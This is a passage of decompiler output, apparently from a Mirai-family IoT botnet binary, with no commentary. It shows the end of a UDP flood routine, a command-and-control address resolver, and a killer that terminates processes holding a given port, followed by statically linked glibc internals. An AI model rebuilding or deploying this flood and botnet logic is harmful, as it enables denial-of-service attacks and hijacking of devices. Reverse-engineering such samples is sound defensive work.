      sVar4 = (short)((uVar12 & 0xffffffff) % 0xd8ef) + 10000;
      uVar16 = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
    }
    *(undefined2 *)param_2->sa_data = uVar16;
    iVar8 = socket(2,2,0x11);
    *(int *)((long)pvVar11 + lVar17 * 4) = iVar8;
    if (iVar8 == -1) {
      return;
    }
    local_48.sa_data._0_2_ = uVar6;
    local_48.sa_family = 2;
    local_48.sa_data._2_4_ = 0;
    bind(iVar8,&local_48,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      uVar9 = rand_next();
      uVar7 = (uVar9 >> (param_2[1].sa_data[2] & 0x1fU)) +
              (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 * 0x1000000;
    }
    connect(iVar8,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  do {
    for (lVar17 = 0; (int)lVar17 < (int)(uint)param_1; lVar17 = lVar17 + 1) {
      if (__s == (char *)0x0) {
        __buf = *(char **)((long)pvVar10 + lVar17 * 8);
        if (cVar1 != '\0') {
          rand_str(__buf,uVar13 & 0xffff);
        }
        if (bVar2 == 0) {
          iVar8 = *(int *)((long)pvVar11 + lVar17 * 4);
          uVar12 = uVar13;
          goto LAB_004053d8;
        }
        for (iVar8 = 0; iVar8 < (int)(uint)bVar2; iVar8 = iVar8 + 1) {
          send(*(int *)((long)pvVar11 + lVar17 * 4),__buf,uVar13 & 0xffff,0x4000);
        }
      }
      else {
        uVar12 = strlen(__s);
        iVar8 = 0;
        uVar13 = uVar12 & 0xffffffff;
        if (bVar2 == 0) {
          iVar8 = *(int *)((long)pvVar11 + lVar17 * 4);
          __buf = __s;
LAB_004053d8:
          send(iVar8,__buf,uVar12 & 0xffff,0x4000);
        }
        else {
          for (; iVar8 < (int)(uint)bVar2; iVar8 = iVar8 + 1) {
            send(*(int *)((long)pvVar11 + lVar17 * 4),__s,uVar12 & 0xffff,0x4000);
          }
        }
      }
    }
  } while( true );
}

// ---- huawei_kill @ 0040541f ----

void huawei_kill(void)

{
  kill(huawei_scanner_pid,9);
  return;
}

// ---- teardown_connection @ 00405449 ----

void teardown_connection(void)

{
  if (fd_serv != -1) {
    close(fd_serv);
  }
  fd_serv = 0xffffffff;
  sleep(1);
  return;
}

// ---- resolve_cnc_addr @ 0040546f ----

void resolve_cnc_addr(void)

{
  long lVar1;
  int iVar2;
  char *__cp;
  byte *pbVar3;
  ulong uVar4;
  in_addr local_1c [3];
  
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar2 = inet_aton(__cp,local_1c);
  if (iVar2 == 0) {
    pbVar3 = (byte *)resolv_lookup(__cp);
    table_lock_val(1);
    if (pbVar3 != (byte *)0x0) {
      lVar1 = *(long *)(pbVar3 + 8);
      uVar4 = rand_next();
      srv_addr._4_4_ = *(undefined4 *)(lVar1 + ((uVar4 & 0xffffffff) % (ulong)*pbVar3) * 4);
      resolv_entries_free(pbVar3);
      srv_addr._2_2_ = 0x2be2;
    }
  }
  else {
    srv_addr._2_2_ = 0x2be2;
    srv_addr._4_4_ = local_1c[0].s_addr;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 00405907 ----

void nvr_scanner_kill(void)

{
  kill(nvr_scanner_pid,9);
  return;
}

// ---- killer_kill_by_port @ 00406031 ----

int killer_kill_by_port(undefined4 param_1)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  undefined2 uVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  __pid_t __pid;
  long lVar9;
  char *pcVar10;
  DIR *__dirp;
  dirent64 *pdVar11;
  undefined8 uVar12;
  ssize_t sVar13;
  DIR *__dirp_00;
  long lVar14;
  byte *pbVar15;
  long lVar16;
  undefined8 local_2259;
  undefined8 uStack_2251;
  undefined2 local_2249;
  undefined2 local_2247;
  undefined1 local_2245;
  byte local_2239 [513];
  char local_2038 [4096];
  char local_1038 [4104];
  
  local_2259 = 0;
  uStack_2251 = 0;
  pcVar10 = local_2038;
  for (lVar14 = 0x400; lVar14 != 0; lVar14 = lVar14 + -1) {
    pcVar10[0] = '\0';
    pcVar10[1] = '\0';
    pcVar10[2] = '\0';
    pcVar10[3] = '\0';
    pcVar10 = pcVar10 + 4;
  }
  pcVar10 = local_1038;
  for (lVar14 = 0x400; lVar14 != 0; lVar14 = lVar14 + -1) {
    pcVar10[0] = '\0';
    pcVar10[1] = '\0';
    pcVar10[2] = '\0';
    pcVar10[3] = '\0';
    pcVar10 = pcVar10 + 4;
  }
  pbVar15 = local_2239;
  for (lVar14 = 0x201; lVar14 != 0; lVar14 = lVar14 + -1) {
    *pbVar15 = 0;
    pbVar15 = pbVar15 + 1;
  }
  util_itoa(CONCAT11((char)param_1,(char)((uint)param_1 >> 8)),0x10,&local_2249);
  iVar5 = util_strlen(&local_2249);
  uVar4 = local_2249;
  if (iVar5 == 2) {
    local_2245 = 0;
    local_2249 = 0x3030;
    local_2247 = uVar4;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar5 = open("/proc/net/tcp",0);
  if (iVar5 != -1) {
LAB_00406105:
    do {
      do {
        do {
          lVar14 = util_fdgets(local_2239,0x200,iVar5);
          if (lVar14 == 0) goto LAB_00406213;
          lVar14 = 0;
          do {
            lVar16 = lVar14;
            bVar1 = local_2239[lVar16];
            if (bVar1 == 0) goto LAB_00406105;
            lVar14 = lVar16 + 1;
          } while (bVar1 != 0x3a);
          lVar16 = (long)((int)lVar16 + 2);
          lVar14 = lVar16;
          do {
            lVar9 = lVar14;
            lVar14 = lVar9 + 1;
          } while ((local_2239[lVar9] & 0xdf) != 0);
          pbVar15 = local_2239 + lVar16;
          local_2239[(int)lVar9] = 0;
          uVar6 = util_strlen(pbVar15);
          iVar7 = util_stristr(pbVar15,uVar6,&local_2249);
        } while (iVar7 == -1);
        bVar3 = false;
        bVar2 = false;
        iVar7 = 0;
        lVar14 = (long)((int)lVar9 + 2);
        while( true ) {
          bVar1 = local_2239[lVar14];
          iVar8 = (int)lVar14;
          if (bVar1 == 0) break;
          lVar14 = lVar14 + 1;
          if ((bVar1 == 0x20) || (bVar1 == 9)) {
            bVar2 = true;
          }
          else if (bVar2) {
            iVar7 = iVar7 + 1;
            if (iVar7 == 1) {
              bVar2 = false;
              if (local_2239[iVar8 + 1] == 0x41) {
                bVar3 = true;
              }
            }
            else {
              if (iVar7 == 7) break;
              bVar2 = false;
            }
          }
        }
      } while (!bVar3);
      lVar14 = (long)iVar8;
      do {
        lVar16 = lVar14;
        lVar14 = lVar16 + 1;
      } while ((local_2239[lVar16] & 0xdf) != 0);
      pbVar15 = local_2239 + iVar8;
      local_2239[(int)lVar16] = 0;
      iVar7 = util_strlen(pbVar15);
    } while (0xf < iVar7);
    util_strcpy(&local_2259,pbVar15);
LAB_00406213:
    close(iVar5);
    iVar5 = util_strlen(&local_2259);
    if (iVar5 != 0) {
      iVar5 = 0;
      pcVar10 = (char *)table_retrieve_val(0xc,0);
      __dirp = opendir(pcVar10);
      if (__dirp != (DIR *)0x0) {
        while ((pdVar11 = readdir64(__dirp), pdVar11 != (dirent64 *)0x0 && (iVar5 == 0))) {
          if ((byte)(pdVar11->d_name[0] - 0x30U) < 10) {
            pcVar10 = pdVar11->d_name;
            uVar12 = table_retrieve_val(0xc,0);
            util_strcpy(local_2038,uVar12);
            iVar7 = util_strlen(local_2038);
            util_strcpy(local_2038 + iVar7,pcVar10);
            uVar12 = table_retrieve_val(0xd,0);
            iVar7 = util_strlen(local_2038);
            util_strcpy(local_2038 + iVar7,uVar12);
            sVar13 = readlink(local_2038,local_1038,0x1000);
            if (sVar13 != -1) {
              uVar12 = table_retrieve_val(0xc,0);
              util_strcpy(local_2038,uVar12);
              iVar7 = util_strlen(local_2038);
              util_strcpy(local_2038 + iVar7,pcVar10);
              table_retrieve_val(0xe,0);
              iVar7 = util_strlen(local_2038);
              util_strcpy(local_2038 + iVar7);
              __dirp_00 = opendir(local_2038);
              if (__dirp_00 != (DIR *)0x0) {
                while ((pdVar11 = readdir64(__dirp_00), pdVar11 != (dirent64 *)0x0 && (iVar5 == 0)))
                {
                  util_zero(local_1038,0x1000);
                  uVar12 = table_retrieve_val(0xc,0);
                  util_strcpy(local_2038,uVar12);
                  iVar7 = util_strlen(local_2038);
                  util_strcpy(local_2038 + iVar7,pcVar10);
                  uVar12 = table_retrieve_val(0xe,0);
                  iVar7 = util_strlen(local_2038);
                  util_strcpy(local_2038 + iVar7,uVar12);
                  iVar7 = util_strlen(local_2038);
                  util_strcpy(local_2038 + iVar7,0x480f06);
                  iVar7 = util_strlen(local_2038);
                  util_strcpy(local_2038 + iVar7,pdVar11->d_name);
                  sVar13 = readlink(local_2038,local_1038,0x1000);
                  if (sVar13 != -1) {
                    uVar6 = util_strlen(local_1038);
                    iVar7 = util_stristr(local_1038,uVar6,&local_2259);
                    if (iVar7 != -1) {
                      iVar5 = 1;
                      __pid = util_atoi(pcVar10,10);
                      kill(__pid,9);
                    }
                  }
                }
                closedir(__dirp_00);
              }
            }
          }
        }
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xc);
      table_lock_val(0xd);
      table_lock_val(0xe);
      return iVar5;
    }
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
  }
  return 0;
}

// ---- kill @ 004096e0 ----
int kill(__pid_t __pid,int __sig)

{
  syscall();
  return 0x3e;
}

// ---- __abort_fork_reset_child @ 00409780 ----

void __abort_fork_reset_child(void)

{
  lock._48_8_ = 0;
  lock._0_16_ = (undefined1  [16])0x0;
  lock._16_16_ = (undefined1  [16])0x0;
  lock._32_16_ = (undefined1  [16])0x0;
  return;
}

// ---- __isoc23_strtoll @ 0040a440 ----

void __isoc23_strtoll(void)

{
  ____strtoll_l_internal();
  return;
}

// ---- __isoc23_strtol_l @ 0040aa50 ----

void __isoc23_strtol_l(void)

{
  ____strtoll_l_internal();
  return;
}

// ---- __pthread_kill_implementation.constprop.0 @ 0040b5c0 ----
undefined4 __pthread_kill_implementation_constprop_0(long param_1,undefined4 param_2)

{
  int *piVar1;
  int iVar2;
  __pid_t _Var3;
  undefined1 *puVar4;
  long in_FS_OFFSET;
  undefined1 auStack_38 [8];
  long local_30;
  
  puVar4 = auStack_38;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 == *(long *)(in_FS_OFFSET + 0x10)) {
    syscall();
    _Var3 = getpid();
    puVar4 = (undefined1 *)0xba;
    syscall();
  }
  else {
    syscall();
    piVar1 = (int *)(param_1 + 0x904);
    LOCK();
    iVar2 = *piVar1;
    if (iVar2 == 0) {
      *piVar1 = 1;
    }
    UNLOCK();
    if (iVar2 != 0) {
      __lll_lock_wait_private(piVar1,&sigall_set);
    }
    if (*(char *)(param_1 + 0x901) == '\0') {
      getpid();
      syscall();
    }
    LOCK();
    iVar2 = *piVar1;
    *piVar1 = 0;
    UNLOCK();
    if (1 < iVar2) {
      __lll_lock_wake_private(piVar1);
    }
    param_2 = 0;
    _Var3 = 2;
    syscall();
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail(_Var3,puVar4,param_2);
}

// ---- __pthread_kill_internal @ 0040b740 ----
undefined4 __pthread_kill_internal(long param_1,undefined4 param_2)

{
  int *piVar1;
  int iVar2;
  __pid_t _Var3;
  undefined1 *puVar4;
  long in_FS_OFFSET;
  undefined1 auStack_38 [8];
  long lStack_30;
  
  puVar4 = auStack_38;
  lStack_30 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 == *(long *)(in_FS_OFFSET + 0x10)) {
    syscall();
    _Var3 = getpid();
    puVar4 = (undefined1 *)0xba;
    syscall();
  }
  else {
    syscall();
    piVar1 = (int *)(param_1 + 0x904);
    LOCK();
    iVar2 = *piVar1;
    if (iVar2 == 0) {
      *piVar1 = 1;
    }
    UNLOCK();
    if (iVar2 != 0) {
      __lll_lock_wait_private(piVar1,&sigall_set);
    }
    if (*(char *)(param_1 + 0x901) == '\0') {
      getpid();
      syscall();
    }
    LOCK();
    iVar2 = *piVar1;
    *piVar1 = 0;
    UNLOCK();
    if (1 < iVar2) {
      __lll_lock_wake_private(piVar1);
    }
    param_2 = 0;
    _Var3 = 2;
    syscall();
  }
  if (lStack_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail(_Var3,puVar4,param_2);
}

// ---- pthread_kill @ 0040b750 ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- _int_free_maybe_consolidate.part.0 @ 0040dc70 ----

void _int_free_maybe_consolidate_part_0(undefined4 *param_1)

{
  undefined8 *puVar1;
  uint uVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  ulong uVar6;
  void *pvVar7;
  ulong uVar8;
  long *plVar9;
  ulong uVar10;
  undefined8 *__addr;
  undefined4 *puVar11;
  long *plVar12;
  long in_FS_OFFSET;
  char local_41;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1[2] == 0) {
    if (param_1 == &main_arena) goto LAB_0040dee0;
LAB_0040dcaa:
    uVar8 = DAT_004ad248;
    plVar12 = *(long **)(param_1 + 0x18);
    if (DAT_004ad270 == 0) {
      __addr = (undefined8 *)((ulong)plVar12 & 0xfffffffffc000000);
      puVar11 = (undefined4 *)*__addr;
      if (param_1 != puVar11) goto LAB_0040e0bb;
      uVar6 = 0x4000000;
    }
    else {
      uVar6 = DAT_004ad270 * 4;
      __addr = (undefined8 *)(DAT_004ad270 * -4 & (ulong)plVar12);
      puVar11 = (undefined4 *)*__addr;
      if (param_1 != puVar11) {
LAB_0040e0bb:
        __libc_assert_fail("heap->ar_ptr == av","malloc.c",0x12f3,"_int_free_maybe_consolidate");
      }
    }
    if (plVar12 == __addr + 6) {
      lVar4 = DAT_004ad248 + 0x20;
      do {
        puVar1 = (undefined8 *)__addr[1];
        lVar5 = puVar1[2] + -0x10;
        uVar10 = (ulong)((int)puVar1 + (int)lVar5 & 0xf);
        plVar9 = (long *)((lVar5 - uVar10) + (long)puVar1);
        if (plVar9[1] != 1) {
          __libc_assert_fail("chunksize_nomask (p) == (0 | PREV_INUSE)","arena.c",0x229,"heap_trim")
          ;
        }
        plVar9 = (long *)((long)plVar9 - *plVar9);
        lVar5 = (plVar9[1] & 0xfffffffffffffff8U) + uVar10;
        uVar10 = lVar5 + 0x10;
        if (0x3e < lVar5 + 0xfU) {
          __libc_assert_fail("new_size > 0 && new_size < (long) (2 * MINSIZE)","arena.c",0x22c,
                             "heap_trim");
        }
        if ((plVar9[1] & 1U) == 0) {
          uVar10 = uVar10 + *plVar9;
        }
        if (((long)uVar10 < 1) || (uVar6 <= uVar10)) {
          __libc_assert_fail("new_size > 0 && new_size < max_size","arena.c",0x22f,"heap_trim");
        }
        if ((uVar6 - puVar1[2]) + uVar10 < (ulong)(lVar4 + __addr[4])) {
          uVar10 = plVar12[1];
          break;
        }
        *(long *)(puVar11 + 0x222) = *(long *)(puVar11 + 0x222) - __addr[2];
        if (aligned_heap_area == (long)__addr + uVar6) {
          aligned_heap_area = 0;
        }
        munmap(__addr,uVar6);
        if ((*(byte *)(plVar9 + 1) & 1) == 0) {
          plVar9 = (long *)((long)plVar9 - *plVar9);
          unlink_chunk_isra_0(plVar9);
        }
        if (((long)plVar9 + uVar10 & puVar1[4] - 1) != 0) {
          __libc_assert_fail("((unsigned long) ((char *) p + new_size) & (heap->pagesize - 1)) == 0"
                             ,"arena.c",0x23e,"heap_trim");
        }
        if ((long)plVar9 + uVar10 != puVar1[2] + (long)puVar1) {
          __libc_assert_fail("((char *) p + new_size) == ((char *) heap + heap->size)","arena.c",
                             0x240,"heap_trim");
        }
        uVar10 = uVar10 | 1;
        *(long **)(puVar11 + 0x18) = plVar9;
        plVar9[1] = uVar10;
        __addr = puVar1;
        plVar12 = plVar9;
      } while (plVar9 == puVar1 + 6);
    }
    else {
      uVar10 = plVar12[1];
    }
    uVar2 = __libc_enable_secure;
    uVar10 = uVar10 & 0xfffffffffffffff8;
    if ((((mp_ <= uVar10) && (uVar6 = uVar10 - 0x21, -1 < (long)uVar6)) && (uVar8 < uVar6)) &&
       ((uVar8 = -__addr[4] & uVar6 - uVar8, uVar8 != 0 && (lVar4 = __addr[2] - uVar8, 0x2f < lVar4)
        ))) {
      if ((int)may_shrink_heap_12 < 0) {
        may_shrink_heap_12 = __libc_enable_secure;
        if (__libc_enable_secure == 0) {
          iVar3 = __open64_nocancel("/proc/sys/vm/overcommit_memory",0x80000);
          if (-1 < iVar3) {
            lVar5 = __read_nocancel(iVar3,&local_41,1);
            may_shrink_heap_12 = uVar2;
            if (0 < lVar5) {
              may_shrink_heap_12 = (uint)(local_41 == '2');
            }
            __close_nocancel(iVar3);
          }
          if (may_shrink_heap_12 == 0) goto LAB_0040df41;
        }
LAB_0040dfab:
        pvVar7 = mmap64((void *)((long)__addr + lVar4),uVar8,0,0x32,-1,0);
        if (pvVar7 == (void *)0xffffffffffffffff) goto LAB_0040dea0;
        __addr[3] = lVar4;
      }
      else {
        if (may_shrink_heap_12 != 0) goto LAB_0040dfab;
LAB_0040df41:
        madvise((void *)((long)__addr + lVar4),uVar8,4);
      }
      __addr[2] = lVar4;
      *(ulong *)(puVar11 + 0x222) = *(long *)(puVar11 + 0x222) - uVar8;
      plVar12[1] = uVar10 - uVar8 | 1;
    }
  }
  else {
    malloc_consolidate(param_1);
    if (param_1 != &main_arena) goto LAB_0040dcaa;
LAB_0040dee0:
    if (mp_ <= (*(ulong *)(*(long *)(param_1 + 0x18) + 8) & 0xfffffffffffffff8)) {
      if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
        systrim_constprop_0(DAT_004ad248);
        return;
      }
      goto LAB_0040e0da;
    }
  }
LAB_0040dea0:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
LAB_0040e0da:
  __stack_chk_fail();
}

// ---- __malloc_fork_lock_parent @ 004106b0 ----

ulong __malloc_fork_lock_parent(void)

{
  uint uVar1;
  ulong in_RAX;
  ulong uVar2;
  uint *puVar3;
  bool bVar4;
  
  if (__malloc_initialized != '\0') {
    LOCK();
    bVar4 = list_lock == 0;
    if (bVar4) {
      list_lock = 1;
    }
    UNLOCK();
    if (!bVar4) {
      __lll_lock_wait_private(&list_lock);
    }
    puVar3 = &main_arena;
    do {
      LOCK();
      uVar1 = *puVar3;
      if (uVar1 == 0) {
        *puVar3 = 1;
        uVar2 = 0;
      }
      else {
        uVar2 = (ulong)uVar1;
      }
      UNLOCK();
      if (uVar1 != 0) {
        uVar2 = __lll_lock_wait_private(puVar3);
      }
      puVar3 = *(uint **)(puVar3 + 0x21c);
    } while (puVar3 != &main_arena);
    return uVar2;
  }
  return in_RAX;
}

// ---- __malloc_fork_unlock_parent @ 00410740 ----

void __malloc_fork_unlock_parent(void)

{
  int iVar1;
  int *piVar2;
  
  if (__malloc_initialized == '\0') {
    return;
  }
  piVar2 = &main_arena;
  do {
    LOCK();
    iVar1 = *piVar2;
    *piVar2 = 0;
    UNLOCK();
    if (1 < iVar1) {
      __lll_lock_wake_private(piVar2);
    }
    iVar1 = list_lock;
    piVar2 = *(int **)(piVar2 + 0x21c);
  } while (piVar2 != &main_arena);
  LOCK();
  list_lock = 0;
  UNLOCK();
  if (iVar1 < 2) {
    return;
  }
  __lll_lock_wake_private(&list_lock);
  return;
}

// ---- __malloc_fork_unlock_child @ 004107c0 ----

void __malloc_fork_unlock_child(void)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  long in_FS_OFFSET;
  
  if (__malloc_initialized != '\0') {
    free_list_lock = 0;
    puVar1 = *(undefined4 **)(in_FS_OFFSET + -0x18);
    if (puVar1 != (undefined4 *)0x0) {
      *(undefined8 *)(puVar1 + 0x220) = 1;
    }
    free_list = (undefined4 *)0x0;
    puVar3 = &main_arena;
    do {
      *puVar3 = 0;
      if (puVar1 != puVar3) {
        *(undefined8 *)(puVar3 + 0x220) = 0;
        puVar2 = puVar3;
        *(undefined4 **)(puVar3 + 0x21e) = free_list;
        free_list = puVar2;
      }
      puVar3 = *(undefined4 **)(puVar3 + 0x21c);
    } while (puVar3 != &main_arena);
    list_lock = 0;
  }
  return;
}

// ---- fork @ 0041ea00 ----
__pid_t fork(void)

{
  undefined8 *puVar1;
  char cVar2;
  int iVar3;
  undefined8 uVar4;
  long lVar5;
  long lVar6;
  uint *puVar7;
  undefined8 *puVar8;
  long *plVar9;
  ulong uVar10;
  long *plVar11;
  undefined8 *puVar12;
  undefined8 *puVar13;
  undefined4 uVar14;
  long in_FS_OFFSET;
  bool bVar15;
  bool bVar16;
  byte bVar17;
  undefined1 local_108 [200];
  long local_40;
  
  cVar2 = __libc_single_threaded;
  bVar17 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  bVar15 = __libc_single_threaded == '\0';
  uVar4 = __run_prefork_handlers(bVar15);
  if (cVar2 == '\0') {
    if (PTR_004acf90 != (undefined *)0x0) {
      func_0x00000000(local_108);
    }
    _IO_proc_file_chain_lock();
    _IO_list_lock();
    if (PTR___malloc_fork_lock_parent_004acf58 == (undefined *)0x0) {
      iVar3 = _Fork();
    }
    else {
      __malloc_fork_lock_parent();
      iVar3 = _Fork();
    }
    if (iVar3 != 0) {
      uVar14 = *(undefined4 *)(in_FS_OFFSET + -0x10);
      if (PTR___malloc_fork_unlock_parent_004acfd0 != (undefined *)0x0) {
        __malloc_fork_unlock_parent();
      }
      _IO_list_unlock();
      _IO_proc_file_chain_unlock();
      goto LAB_0041ea60;
    }
    __nptl_nthreads = 1;
    _dl_stack_cache_lock = 0;
    __default_pthread_attr_lock = 0;
    __fork_generation = __fork_generation + 4;
    if (PTR_004acf50 != (undefined *)0x0) {
      func_0x00000000();
    }
    if (PTR_004acfb0 != (undefined *)0x0) {
      func_0x00000000();
    }
    if (PTR___getrandom_fork_subprocess_004acf30 != (undefined *)0x0) {
      __getrandom_fork_subprocess();
    }
    if (PTR___abort_fork_reset_child_004acfc0 != (undefined *)0x0) {
      __abort_fork_reset_child();
    }
    if (PTR___malloc_fork_unlock_child_004acf80 != (undefined *)0x0) {
      __malloc_fork_unlock_child();
    }
    for (lVar5 = _IO_iter_begin(); lVar6 = _IO_iter_end(), lVar5 != lVar6;
        lVar5 = _IO_iter_next(lVar5)) {
      puVar7 = (uint *)_IO_iter_file(lVar5);
      if ((*puVar7 & 0x8000) == 0) {
        lVar6 = _IO_iter_file(lVar5);
        puVar1 = *(undefined8 **)(lVar6 + 0x88);
        *puVar1 = 0;
        puVar1[1] = 0;
      }
    }
    _IO_list_resetlock();
    _IO_proc_file_chain_resetlock();
    if (PTR_004acf10 != (undefined *)0x0) {
      func_0x00000000(local_108);
    }
  }
  else {
    iVar3 = _Fork();
    if (iVar3 != 0) {
      uVar14 = *(undefined4 *)(in_FS_OFFSET + -0x10);
LAB_0041ea60:
      __run_postfork_handlers(2,bVar15,uVar4);
      if (iVar3 < 0) {
        *(undefined4 *)(in_FS_OFFSET + -0x10) = uVar14;
      }
      goto LAB_0041ea7b;
    }
    __fork_generation = __fork_generation + 4;
  }
  _dl_load_lock._32_8_ = 0;
  _dl_load_lock._20_12_ = SUB1612((undefined1  [16])0x0,4);
  _dl_load_lock._16_4_ = 1;
  _dl_load_tls_lock._32_8_ = 0;
  _dl_load_tls_lock._20_12_ = SUB1612((undefined1  [16])0x0,4);
  _dl_load_tls_lock._16_4_ = 1;
  _dl_load_lock._0_16_ = (undefined1  [16])0x0;
  _dl_load_tls_lock._0_16_ = (undefined1  [16])0x0;
  puVar1 = *(undefined8 **)(in_FS_OFFSET + 0x10);
  if (_dl_in_flight_stack != 0) {
    plVar11 = (long *)(_dl_in_flight_stack & 0xfffffffffffffffe);
    if ((_dl_in_flight_stack & 1) == 0) {
      lVar5 = *plVar11;
      plVar11 = (long *)plVar11[1];
      *(long **)(lVar5 + 8) = plVar11;
      *plVar11 = lVar5;
LAB_0041eed3:
      _dl_in_flight_stack = 0;
    }
    else {
      puVar8 = &_dl_stack_used;
      plVar9 = (long *)_dl_stack_used[1];
      puVar13 = _dl_stack_used;
      if ((undefined8 **)plVar9 == &_dl_stack_used) {
        puVar8 = &_dl_stack_cache;
        plVar9 = (long *)_dl_stack_cache[1];
        puVar13 = _dl_stack_cache;
        if ((undefined8 **)plVar9 == &_dl_stack_cache) goto LAB_0041eed3;
      }
      if (plVar11 != plVar9) {
        __libc_assert_fail("l->next->prev == elem","../sysdeps/nptl/fork.h",0x55,"reclaim_stacks");
      }
      *plVar11 = (long)puVar13;
      _dl_in_flight_stack = 0;
      plVar11[1] = (long)puVar8;
      *puVar8 = plVar11;
    }
  }
  puVar13 = _dl_stack_used;
  if ((undefined8 **)_dl_stack_used == &_dl_stack_used) {
    if ((undefined8 **)_dl_stack_user != &_dl_stack_user) goto LAB_0041ecee;
  }
  else {
    do {
      if (puVar1 != puVar13 + -0x58) {
        _dl_stack_cache_actsize = _dl_stack_cache_actsize + puVar13[0x7b];
        *(undefined4 *)(puVar13 + 2) = 0;
        if (*(char *)(puVar13 + 0x6a) != '\0') {
          puVar8 = puVar13 + 0x4b;
          puVar13[10] = 0;
          puVar13[0x49] = 0;
          puVar12 = (undefined8 *)((ulong)(puVar13 + 0xb) & 0xfffffffffffffff8);
          for (uVar10 = (ulong)(((int)puVar13 -
                                (int)(undefined8 *)((ulong)(puVar13 + 0xb) & 0xfffffffffffffff8)) +
                                0x250U >> 3); uVar10 != 0; uVar10 = uVar10 - 1) {
            *puVar12 = 0;
            puVar12 = puVar12 + (ulong)bVar17 * -2 + 1;
          }
          *(undefined1 *)(puVar13 + 0x6a) = 0;
          do {
            puVar12 = (undefined8 *)*puVar8;
            if (puVar12 != (undefined8 *)0x0) {
              *puVar12 = 0;
              puVar12[0x3f] = 0;
              uVar10 = (ulong)(((int)puVar12 -
                               (int)(undefined8 *)((ulong)(puVar12 + 1) & 0xfffffffffffffff8)) +
                               0x200U >> 3);
              puVar12 = (undefined8 *)((ulong)(puVar12 + 1) & 0xfffffffffffffff8);
              for (; uVar10 != 0; uVar10 = uVar10 - 1) {
                *puVar12 = 0;
                puVar12 = puVar12 + (ulong)bVar17 * -2 + 1;
              }
              *(undefined1 *)(puVar13 + 0x6a) = 1;
            }
            puVar8 = puVar8 + 1;
          } while (puVar8 != puVar13 + 0x6a);
        }
        if (PTR___getrandom_reset_state_004acf48 != (undefined *)0x0) {
          __getrandom_reset_state(puVar13 + -0x58);
        }
      }
      puVar13 = (undefined8 *)*puVar13;
    } while ((undefined8 **)puVar13 != &_dl_stack_used);
    if ((undefined8 **)_dl_stack_user != &_dl_stack_user) {
LAB_0041ecee:
      bVar16 = PTR___getrandom_reset_state_004acf48 != (undefined *)0x0;
      puVar13 = _dl_stack_user;
      do {
        if ((puVar1 != puVar13 + -0x58) && (bVar16)) {
          __getrandom_reset_state();
        }
        puVar13 = (undefined8 *)*puVar13;
      } while ((undefined8 **)puVar13 != &_dl_stack_user);
    }
    if ((undefined8 **)_dl_stack_used != &_dl_stack_used) {
      _dl_stack_used[1] = &_dl_stack_cache;
      *DAT_004b4308 = _dl_stack_cache;
      _dl_stack_cache[1] = DAT_004b4308;
      _dl_stack_cache = _dl_stack_used;
    }
  }
  plVar11 = (long *)puVar1[0x59];
  lVar5 = puVar1[0x58];
  *(long **)(lVar5 + 8) = plVar11;
  *plVar11 = lVar5;
  _dl_stack_used = &_dl_stack_used;
  DAT_004b4308 = &_dl_stack_used;
  _dl_stack_user = &_dl_stack_user;
  _DAT_004b42f8 = &_dl_stack_user;
  puVar13 = puVar1 + 0x58;
  if (*(char *)(in_FS_OFFSET + 0x612) == '\0') {
    puVar1[0x58] = &_dl_stack_used;
    puVar1[0x59] = &_dl_stack_used;
    _dl_stack_used = puVar13;
    DAT_004b4308 = puVar13;
  }
  else {
    _DAT_004b42f8 = puVar13;
    puVar1[0x58] = &_dl_stack_user;
    puVar1[0x59] = &_dl_stack_user;
    _dl_stack_user = puVar13;
  }
  iVar3 = 0;
  __run_postfork_handlers(1,bVar15,uVar4);
LAB_0041ea7b:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar3;
  }
  __stack_chk_fail();
}

// ---- __register_atfork @ 0041efc0 ----
undefined8
__register_atfork(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  long lVar2;
  char cVar3;
  long lVar4;
  undefined8 *puVar5;
  bool bVar6;
  
  LOCK();
  bVar6 = atfork_lock == 0;
  if (bVar6) {
    atfork_lock = 1;
  }
  UNLOCK();
  if (!bVar6) {
    __lll_lock_wait_private(&atfork_lock);
  }
  if (fork_handler_counter == 0) {
    DAT_004b3ab0 = &DAT_004b3ab8;
    DAT_004b3aa8 = _UNK_004860f8;
    fork_handlers = 0;
LAB_0041f016:
    puVar5 = (undefined8 *)(DAT_004b3ab0 + fork_handlers * 0x28);
  }
  else {
    if (DAT_004b3aa8 == -1) goto LAB_0041f100;
    if (fork_handlers != DAT_004b3aa8) goto LAB_0041f016;
